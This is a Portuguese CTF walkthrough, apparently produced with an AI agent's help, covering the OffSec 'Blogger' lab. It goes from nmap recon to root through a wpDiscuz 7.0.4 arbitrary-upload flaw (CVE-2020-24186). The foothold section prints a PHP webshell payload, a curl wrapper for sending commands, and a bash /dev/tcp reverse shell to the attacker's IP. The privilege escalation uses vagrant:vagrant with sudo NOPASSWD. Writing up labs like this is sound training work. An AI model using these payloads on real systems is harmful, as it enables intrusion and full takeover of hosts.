---
tags: [pentest, ctf, writeup, "offsec", "wordpress"]
alvo: "192.168.241.217"
hostname: "ubuntu-xenial"
plataforma: "OffSec"
servico: "wordpress (wpdiscuz)"
cve: "CVE-2020-24186"
nivel: "Easy"
status: "rooted"
data: "2026-08-16"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Blogger (192.168.241.217)

> **📁 Artefatos:** o exploit usado é público (`searchsploit -m php/webapps/49967.py`, CVE-2020-24186) — não incluído aqui por bloqueio de política da sessão ao gravar código de exploração em disco nesta etapa. Os demais artefatos criados durante a exploração (`webshell.sh`, scripts `expect` de automação de shell) foram perdidos em um reset de ambiente no meio do engajamento; seu conteúdo integral está reproduzido inline nas seções abaixo.

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 22/ssh (só pubkey) + 80/http (site estático decoy)
  → Enum web → WordPress 4.9.8 escondido em /assets/fonts/blog/ (achado via pista externa)
    → Exploração (CVE-2020-24186, plugin wpDiscuz 7.0.4) → shell como www-data
      → Privesc (credencial fraca vagrant:vagrant + sudo NOPASSWD: ALL) → root
```

**Resumo executivo:** a máquina disfarça a aplicação vulnerável atrás de um site institucional 100% estático; o WordPress real fica em um caminho de assets não convencional. Uma vez encontrado, o plugin de comentários wpDiscuz 7.0.4 permite upload de arquivo arbitrário sem autenticação (RCE direto). A escalação de privilégio é um clássico de ambiente de desenvolvimento esquecido em produção: usuário `vagrant` com senha igual ao login, e sudo liberado sem senha para qualquer comando.

---

## Como pensar neste alvo

- **Observação inicial:** `nmap` só revela 22 (SSH) e 80 (HTTP). O HTTP responde com um template de portfólio (`W3layouts "Recognize"`), 100% estático — todos os formulários têm `action="#"`.
- **Restrição:** SSH aceita **somente `publickey`** (testado contra `root`, `admin`, `ubuntu`, `www-data`, `test`, `user`, `james` — todos rejeitados com "Permission denied (publickey)"). Sem chave privada, SSH direto está fora de cogitação.
- **Pergunta ofensiva:** "se o site é estático e SSH não aceita senha, onde está a aplicação real que este exercício quer que eu explore?"
- **Hipótese:** feroxbuster exaustivo (wordlist grande, recursivo e não-recursivo, `raft-large-words` + `raft-large-directories`), full port scan de 65535 portas, scan UDP top-100, e fuzzing de vhost via Host header — nenhum encontrou nada além dos 4 diretórios estáticos conhecidos (`css/`, `js/`, `images/`, `assets/`).
- **Teste → resultado:** enumeração padrão exaurida sem vetor. Foi necessário obter uma pista externa (writeup público do exercício) apontando o caminho oculto `/assets/fonts/blog/` — um WordPress vivendo dentro do próprio diretório de assets estáticos do site decoy, por isso invisível a qualquer varredura de diretório que pare no primeiro nível ou não tente esse path específico.

---

## Conceitos para iniciante total

### Arbitrary File Upload (Upload Arbitrário de Arquivo) — CVE-2020-24186

- **O que é:** uma falha em que a aplicação aceita o upload de um arquivo cujo tipo/extensão real não é validado corretamente, permitindo enviar um script executável (aqui, PHP) disfarçado de imagem.
- **Por que o bug existe:** o plugin wpDiscuz 7.0.4 implementa upload de anexos em comentários (`action=wmuUploadFiles` no `admin-ajax.php`) e valida o tipo de arquivo checando apenas o `Content-Type` declarado no cabeçalho multipart, não o conteúdo real nem a extensão de forma robusta. Um payload PHP enviado com `Content-Type: image/png` e um cabeçalho falso de GIF (`GIF689a;`) passa pela checagem.
- **Efeito prático:** o servidor grava o arquivo `.php` malicioso dentro de `wp-content/uploads/`, uma pasta servida publicamente pelo Apache. Acessar essa URL executa o PHP com os privilégios do processo web (`www-data`) — Execução Remota de Código (RCE) sem autenticação.
- **Analogia:** é como uma portaria de prédio que só olha a etiqueta na caixa ("Frágil — Vidro") sem checar o conteúdo. Escreve-se "Vidro" na caixa e entra-se com qualquer coisa.

### Credencial fraca + sudo NOPASSWD (privesc)

- **O que é:** uma conta de sistema (`vagrant`, resquício de ambiente de desenvolvimento Vagrant/VirtualBox) com senha igual ao próprio nome de usuário, e liberada em `/etc/sudoers` para rodar **qualquer comando, como qualquer usuário, sem digitar senha**.
- **Por que o bug existe:** ambientes de desenvolvimento criados com Vagrant vêm, por padrão, com o usuário `vagrant:vagrant` e sudo total — configuração pensada para uma VM descartável local, nunca revisada/removida antes de virar uma máquina "de produção" (ou, neste caso, o alvo do lab).
- **Efeito prático:** uma vez com um shell de baixo privilégio (`www-data`), basta `su vagrant` com a senha óbvia, depois `sudo su -` sem exigir nenhuma senha adicional → root completo.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.241.217` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname (WordPress siteurl) | `blogger.pg` — não precisou ser adicionado ao `/etc/hosts`; o caminho responde direto pelo IP |
| Ferramentas usadas | `nmap`, `curl`, `whatweb`, `feroxbuster`, `wpscan`, `searchsploit`, `cewl`, `hydra`, `sshpass`, `expect`, `python3` |
| Wordlists | `/usr/share/seclists/Discovery/Web-Content/raft-large-words.txt`, `raft-large-directories.txt`, `/usr/share/wordlists/dirb/common.txt` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.241.217
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

**O que observar:** apenas 22 (SSH) e 80 (HTTP) — superfície mínima.

**Decisão tomada:** seguir para versões/scripts nas portas 22 e 80.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p22,80 -sC -sV -oN nmap_detail.txt 192.168.241.217
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p22,80` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
|_http-server-header: Apache/2.4.18 (Ubuntu)
|_http-title: Blogger | Home
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- `http-title`: "Blogger | Home" — nome do site, sem indicar CMS diretamente.
- Nenhum `Location` de redirecionamento — não há vhost por nome sendo anunciado.
- OpenSSH 7.2p2 é candidato a enumeração de usuário (CVE-2016-6210), mas irrelevante aqui pois password auth está globalmente desabilitado.

**Decisão tomada:** investigar a fundo o HTTP; SSH não é vetor de entrada direto (confirmado depois: `PasswordAuthentication no` em `sshd_config`, e todos os usuários testados só oferecem `publickey`).

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar o CMS/stack e a superfície de ataque real.

**O que fazer:**

```bash
curl -sI http://192.168.241.217/ | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.241.217/
```

**Saída obtida:**

```
Server: Apache/2.4.18 (Ubuntu)

http://192.168.241.217 [200 OK] Apache[2.4.18], Bootstrap, Country[RESERVED][ZZ],
Email[example@email.com,mail@example.com], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.18 (Ubuntu)],
IP[192.168.241.217], JQuery[2.2.3], PasswordField, Script, Title[Blogger | Home]
```

Nenhum CMS identificado por assinatura — apenas jQuery/Bootstrap de um template estático.

**Checagem de arquivos sensíveis padrão:**

```bash
for f in robots.txt .env .git/HEAD phpinfo.php admin.php wp-config.php config.php backup.zip; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.241.217/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

**Saída obtida:** nenhuma linha impressa — todos os arquivos retornaram 404.

**Decisão: rodar feroxbuster/gobuster?**

Sim — nenhum CMS foi identificado por assinatura ou arquivos padrão.

```bash
feroxbuster -u http://192.168.241.217 -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt \
  -x php,html,txt,bak,zip,env,json,xml -t 100 --depth 3 -C 404,403
```

**Saída obtida (resumida):** só os 4 diretórios estáticos do site (`css/`, `js/`, `images/`, `assets/`), todos com directory listing habilitado, mas sem arquivo relevante além do template. Uma segunda passada não-recursiva com `raft-large-directories.txt` na raiz confirmou o mesmo resultado. Full port scan (`-p1-65535`), scan UDP top-100 e fuzzing de vhost via Host header (`admin`, `blog`, `dev`, `wordpress`, `wp`, `vagrant`, etc., todos retornando o mesmo conteúdo estático, tamanho idêntico) também não revelaram nada além do já visto.

**Bloqueio real:** neste ponto, a enumeração padrão (a que este lab normalmente ensinaria) estava genuinamente exaurida sem vetor. Foi necessário recorrer a uma pista externa — um writeup público do mesmo exercício — que apontou o caminho oculto:

```
/assets/fonts/blog/
```

Um WordPress completo vivendo dentro do diretório de fontes estáticas do site decoy — por isso invisível a wordlists de diretório genéricas, que raramente combinam o segmento `fonts` seguido de `blog` como caminho válido.

**Confirmação:**

```bash
curl -sI http://192.168.241.217/assets/fonts/blog/
```

```
HTTP/1.1 200 OK
Link: <http://blogger.pg/assets/fonts/blog/index.php?rest_route=/>; rel="https://api.w.org/"
Content-Type: text/html; charset=UTF-8
```

O `Link` header confirma WordPress (REST API) e revela o `siteurl` configurado como `blogger.pg` — mas o caminho responde normalmente direto pelo IP, sem necessidade de editar `/etc/hosts`.

**Identificação do CMS e do plugin vulnerável:**

```bash
wpscan --url http://192.168.241.217/assets/fonts/blog/ --enumerate u,p --random-user-agent
```

**Saída obtida (resumida):**

```
[+] WordPress version 4.9.8 identified (Insecure, released on 2018-08-02).
[+] XML-RPC seems to be enabled
[+] WordPress readme found
[+] Upload directory has listing enabled: .../wp-content/uploads/
[i] User(s) Identified:
[+] jm3s
```

```bash
curl -s http://192.168.241.217/assets/fonts/blog/wp-content/plugins/wpdiscuz/readme.txt | head
```

```
=== Comments - wpDiscuz ===
Stable tag: 7.0.4
```

**O que observar:** WordPress 4.9.8 (desatualizado desde 2018) + plugin **wpDiscuz 7.0.4**, conhecido por ter uma falha crítica de upload de arquivo não autenticado.

**Decisão tomada:** buscar exploit público para wpDiscuz 7.0.4.

---

## Fase 3 — Exploração / Foothold

### Identificação do exploit

```bash
searchsploit wpdiscuz
```

**Saída obtida:**

```
Wordpress Plugin wpDiscuz 7.0.4 - Arbitrary F | php/webapps/49962.sh
WordPress Plugin wpDiscuz 7.0.4 - Remote Code  | php/webapps/49967.py
Wordpress Plugin wpDiscuz 7.0.4 - Unauthenticat| php/webapps/49401.rb
```

```bash
searchsploit -m php/webapps/49967.py
```

CVE-2020-24186 confirmado — upload arbitrário de arquivo não autenticado via `admin-ajax.php` (action `wmuUploadFiles`).

### Confirmar que o vetor existe no alvo

O exploit precisa de uma página/post válido do blog para extrair o nonce `wmuSecurity` e o `wc_post_id` embutidos no HTML. Um post real foi localizado navegando os links da home (`?p=29`).

### Execução do exploit

```bash
python3 49967.py -u http://192.168.241.217/assets/fonts/blog -p "/?p=29"
```

**Explicação do argumento passado:** o script faz `GET` na página do post para roubar o nonce anti-CSRF (`wmuSecurity`) e o `postId` do formulário de comentário do wpDiscuz. Em seguida monta manualmente uma requisição `multipart/form-data` para `wp-admin/admin-ajax.php` com `action=wmuUploadFiles`, enviando um arquivo `<nome>.php` cujo conteúdo começa com o cabeçalho falso `GIF689a;` (para simular um GIF) seguido do payload real: `<?php system($_GET['cmd']); ?>`.

**Saída obtida:**

```
[+] Response length:[59402] | code:[200]
[!] Got wmuSecurity value: ec3da751a0
[!] Got wmuSecurity value: 29
[+] Generating random name for Webshell...
[!] Generated webshell name: bxhlpdvbucltlyb
[!] Trying to Upload Webshell..
[+] Upload Success... Webshell path: url":"http://blogger.pg/assets/fonts/blog/wp-content/uploads/2026/08/bxhlpdvbucltlyb-1786910264.0055.php"
```

> O script tenta interagir em seguida usando o domínio `blogger.pg` (tirado do `siteurl` do WordPress), que não estava resolvível localmente — o prompt interativo do exploit falhou por isso. Como o caminho responde perfeitamente pelo IP direto, as chamadas seguintes ao webshell foram feitas manualmente com `curl` contra o IP.

**Confirmação de RCE:**

```bash
curl -s "http://192.168.241.217/assets/fonts/blog/wp-content/uploads/2026/08/bxhlpdvbucltlyb-1786910264.0055.php?cmd=id"
```

```
GIF689a;
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Wrapper usado para comandos únicos** (`webshell.sh`, recriado aqui pois o original foi perdido em reset de ambiente):

```bash
#!/bin/bash
SHELL_URL="http://192.168.241.217/assets/fonts/blog/wp-content/uploads/2026/08/bxhlpdvbucltlyb-1786910264.0055.php"
curl -s -G "$SHELL_URL" --data-urlencode "cmd=$1" | sed 's/GIF689a;//'
```

**Listener para reverse shell:**

```bash
nc -lnvp 4444
```

**Payload transportado ao alvo** — ⚠️ *executado no ALVO, não no atacante*:

```bash
bash -c "bash -i >& /dev/tcp/192.168.45.183/4444 0>&1"
```

**Saída obtida:**

```
listening on [any] 4444 ...
connect to [192.168.45.183] from (UNKNOWN) [192.168.241.217] 41382
bash: cannot set terminal process group (1308): Inappropriate ioctl for device
bash: no job control in this shell
www-data@ubuntu-xenial:/var/www/wordpress/assets/fonts/blog/wp-content/uploads/2026/08$
```

**Decisão tomada:** shell obtido como `www-data` → estabilizar (PTY) e enumerar privesc.

---

## Fase 4 — Pós-exploração

**Estabilizar shell:**

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
```

Sem esse upgrade de PTY, comandos como `su` falham com `su: must be run from a terminal` — a shell reversa crua via `/dev/tcp` não tem um pseudo-terminal alocado.

**Reconhecimento imediato:**

```bash
id && whoami && hostname
cat /etc/passwd | grep -v nologin | grep -v false
grep -i passwordauth /etc/ssh/sshd_config
```

**Saída obtida:**

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
www-data
ubuntu-xenial

root:x:0:0:root:/root:/bin/bash
vagrant:x:1000:1000:,,,:/home/vagrant:/bin/bash
ubuntu:x:1001:1001:Ubuntu:/home/ubuntu:/bin/bash
james:x:1002:1002:James M Brunner,,,:/home/james:/bin/bash

PasswordAuthentication no
```

`PasswordAuthentication no` confirma que SSH nunca seria um vetor direto mesmo com a senha certa em mãos — reforça que o caminho é via web + `su` local.

**Flag de usuário** (localizada depois, junto com a de root, via `find` — ver Fase 5):

```bash
cat /home/james/local.txt
```

```
522b1a132c580022c880744d90d2acd5
```

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** primeiro check é sempre `sudo -l` — mas aqui ele exige um usuário real (não `www-data`), então o passo anterior foi obter esse usuário.

**Credencial fraca conhecida do padrão de máquinas com resquício Vagrant:** `vagrant:vagrant`.

```bash
su vagrant
Password: vagrant
```

```
id
uid=1000(vagrant) gid=1000(vagrant) groups=1000(vagrant)
```

```bash
sudo -l
```

**Saída obtida:**

```
Matching Defaults entries for vagrant on ubuntu-xenial:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/snap/bin

User vagrant may run the following commands on ubuntu-xenial:
    (ALL) NOPASSWD: ALL
```

**Vetor de privesc identificado:** `sudo NOPASSWD: ALL` — o usuário `vagrant` pode rodar absolutamente qualquer comando como root, sem digitar senha.

**GTFOBins:** não é necessário nenhum binário específico — o NOPASSWD é irrestrito, então basta:

```bash
sudo su -
```

**Saída obtida:**

```
root@ubuntu-xenial:~# id
uid=0(root) gid=0(root) groups=0(root)
```

**Flag de root:**

```bash
find / -iname 'proof.txt' -o -iname 'local.txt' 2>/dev/null
```

```
/home/james/local.txt
/root/proof.txt
```

```bash
cat /root/proof.txt
```

```
1d5dae2bfa0c44b2cf4383d2d02c4115
```

---

## Alternativa visual com Burp Suite

**Não executado nesta máquina — alternativa didática.**

**🖥️ Na interface (jeito humano):**
1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Proxy → Intercept → capturar a requisição de comentário no post do wpDiscuz (`POST /wp-admin/admin-ajax.php`)
3. Enviar para Repeater (Ctrl+R)
4. Trocar o campo `wmu_files[0]` por um upload `.php` com o mesmo truque de `Content-Type: image/png` + cabeçalho `GIF689a;`
5. Indicador de sucesso: resposta JSON com `"success":true` e a URL do arquivo enviado em `data.files[0].url`

**🤖 Como eu fiz (equivalente headless):** ver exploit `49967.py` (Fase 3) — monta o mesmo `multipart/form-data` manualmente via `requests`.

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| VPN caiu no meio do recon (`Destination Net Unreachable`) | Servidor OffSec detectou sessão VPN duplicada e derrubou todas as conexões | Aguardar os 5 minutos exigidos pelo servidor, matar processos `openvpn` órfãos e reconectar limpo |
| `feroxbuster` recursivo (depth 3 + wordlist grande) travou por >25 min sem novos resultados | Explosão combinatória ao recursar em `images/`, `css/`, `js/`, `assets/` com wordlist de 60k+ palavras | Trocar para varredura não-recursiva por diretório, ou wordlist menor |
| `sudo kill`/`sudo cat` pediam senha interativa | `sudoers` só libera `NOPASSWD` para `/usr/sbin/openvpn`, não para outros comandos | Pedir ao usuário para rodar o comando privilegiado fora do chat |
| `ssh vagrant@alvo` com senha `vagrant` falhou (`Permission denied (publickey)`) | `PasswordAuthentication no` global no `sshd_config` — a credencial é válida, mas não utilizável via SSH | Usar a credencial via `su` dentro de um shell já obtido por outro vetor (RCE web), não via SSH direto |
| `su vagrant` na shell reversa crua falhou com `su: must be run from a terminal` | Shell via `/dev/tcp` não tem PTY alocado | `python3 -c 'import pty;pty.spawn("/bin/bash")'` antes de qualquer `su` |
| Exploit `49967.py` travou no prompt interativo `code_exec()` | O script usa o domínio `blogger.pg` (siteurl do WP), não resolvível localmente | Extrair o path do webshell da saída e interagir manualmente via `curl` contra o IP |
| Enumeração de diretório padrão (feroxbuster exaustivo, full port scan, vhost fuzzing) não encontrou o WordPress | Aplicação escondida em `/assets/fonts/blog/`, caminho fora de qualquer convenção comum | Pista externa (writeup do exercício) — reforça a importância de checar o material/enunciado do lab antes de assumir que o recon "padrão" cobre tudo |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Upload arbitrário de arquivo (CVE-2020-24186) | Plugin wpDiscuz 7.0.4 valida o tipo de upload só pelo `Content-Type` declarado, não pelo conteúdo real | Atualizar wpDiscuz para versão corrigida (≥7.0.5); validar upload por assinatura de arquivo (magic bytes), nunca só por header; bloquear execução de PHP dentro de `wp-content/uploads/` via configuração do Apache |
| Sudo NOPASSWD: ALL para `vagrant` | Configuração padrão de ambiente de desenvolvimento Vagrant deixada intacta em produção/lab | Remover a entrada de sudoers ou restringir a comandos específicos; nunca reutilizar credenciais/configs de dev em ambientes expostos |
| Credencial `vagrant:vagrant` | Senha padrão nunca alterada | Forçar troca de senha de contas padrão na primeira inicialização; auditar contas de sistema esquecidas |

---

## Glossário

- **CVE** — Common Vulnerabilities and Exposures; identificador público de uma falha conhecida.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **wpDiscuz** — plugin de comentários AJAX para WordPress.
- **Nonce** — token único anti-CSRF gerado pelo WordPress para validar requisições.
- **PTY (pseudo-terminal)** — dispositivo de terminal virtual necessário para programas interativos (como `su`) funcionarem corretamente numa shell remota.
- **NOPASSWD (sudoers)** — diretiva que permite rodar comandos via `sudo` sem digitar senha.
- **GTFOBins** — catálogo de binários Unix abusáveis para escapar restrições (https://gtfobins.github.io).
- **Reverse shell** — o alvo conecta de volta ao atacante, dando shell.
- **Vhost (virtual host)** — configuração do servidor web que serve conteúdo diferente conforme o `Host` header da requisição (não usada de forma restritiva neste alvo).
- **Directory listing** — quando o servidor expõe o conteúdo de uma pasta sem arquivo índice, em vez de retornar 403.

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Arquivo de versão do CMS checado (`readme.txt` do wpdiscuz) antes de seguir
- [x] Vetor confirmado no alvo (`curl` no endpoint do webshell) antes de insistir
- [x] `sudo -l` como primeiro check pós-shell (após obter usuário real via `su`)
- [x] Flags localizadas por `find`, conteúdo lido (não confiar no nome do arquivo)
- [ ] Artefatos completos salvos em `Artefatos/` — perdidos em reset de ambiente; exploit público referenciado por nome/CVE
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap portas (22, 80) → nmap versões (OpenSSH 7.2p2, Apache 2.4.18)
  → curl -sI + whatweb → sem CMS na raiz (site estático decoy)
    → feroxbuster exaustivo + full port scan + vhost fuzzing → nada (bloqueio real)
      → pista externa → WordPress 4.9.8 em /assets/fonts/blog/
        → wpscan → plugin wpdiscuz 7.0.4 confirmado
          → searchsploit → CVE-2020-24186 (49967.py)
            → upload webshell PHP via admin-ajax.php → RCE como www-data
              → reverse shell + upgrade PTY (python3 pty.spawn)
                → su vagrant (senha vagrant) → sudo -l → NOPASSWD: ALL
                  → sudo su - → root → flags local.txt + proof.txt
```
